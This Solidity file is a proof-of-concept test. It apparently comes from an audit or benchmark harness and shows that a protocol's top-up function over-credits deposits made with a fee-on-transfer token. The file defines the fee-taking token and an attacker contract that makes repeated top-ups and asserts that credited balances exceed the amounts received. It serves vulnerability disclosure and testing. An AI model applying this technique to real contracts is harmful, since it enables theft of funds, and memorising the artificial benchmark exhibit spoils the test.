// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract FeeOnTransferToken_9010_L04_r1 is IERC20 {
    mapping(address => uint256) private _balances;
    mapping(address => mapping(address => uint256)) private _allowances;
    uint256 private _totalSupply;

    function mint(address to, uint256 amount) public {
        _balances[to] += amount;
        _totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function totalSupply() public view override returns (uint256) {
        return _totalSupply;
    }

    function balanceOf(address account) public view override returns (uint256) {
        return _balances[account];
    }

    function allowance(address owner, address spender) public view override returns (uint256) {
        return _allowances[owner][spender];
    }

    function approve(address spender, uint256 amount) public override returns (bool) {
        _allowances[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address recipient, uint256 amount) public override returns (bool) {
        _transfer(msg.sender, recipient, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) public override returns (bool) {
        require(_allowances[sender][msg.sender] >= amount, "allowance");
        _allowances[sender][msg.sender] -= amount;
        _transfer(sender, recipient, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(_balances[from] >= amount, "balance");
        uint256 fee = amount / 10;
        if (fee == 0 && amount > 0) fee = 1;
        uint256 net = amount - fee;
        _balances[from] -= amount;
        _balances[to] += net;
        _totalSupply -= fee;
        emit Transfer(from, to, net);
        emit Transfer(from, address(0), fee);
    }
}

contract Exploit_9010_L04_r1 is ExhibitHarness {
    FeeOnTransferToken_9010_L04_r1 internal fot;
    MockERC20 internal plain;
    address internal attacker = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        fot = new FeeOnTransferToken_9010_L04_r1();
        plain = new MockERC20();

        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(fot));

        _enableTokens();
        _plainTopUps();
        _fotTopUps();
    }

    function _enableTokens() private {
        blueprint.addPaymentAddress(address(plain));
        blueprint.addPaymentAddress(address(fot));
    }

    function _plainTopUps() private {
        uint256 amount = 1e18;
        uint256 n = 10;
        plain.mint(attacker, amount * n);

        vm.startPrank(attacker);
        plain.approve(address(blueprint), type(uint256).max);
        for (uint256 i = 0; i < n; i++) {
            blueprint.userTopUp(address(plain), amount);
        }
        vm.stopPrank();

        uint256 credited = blueprint.userTopUpMp(attacker, address(plain));
        uint256 received = plain.balanceOf(blueprint.feeCollectionWalletAddress());
        assertEq(credited, received, "plain token exact receipt");
    }

    function _fotTopUps() private {
        uint256 amount = 1e18;
        uint256 n = 10;
        fot.mint(attacker, amount * n);

        vm.startPrank(attacker);
        fot.approve(address(blueprint), type(uint256).max);
        for (uint256 i = 0; i < n; i++) {
            blueprint.userTopUp(address(fot), amount);
        }
        vm.stopPrank();

        uint256 credited = blueprint.userTopUpMp(attacker, address(fot));
        uint256 received = fot.balanceOf(blueprint.feeCollectionWalletAddress());
        assertGt(credited, received, "FOT breaks exact receipt");
    }
}
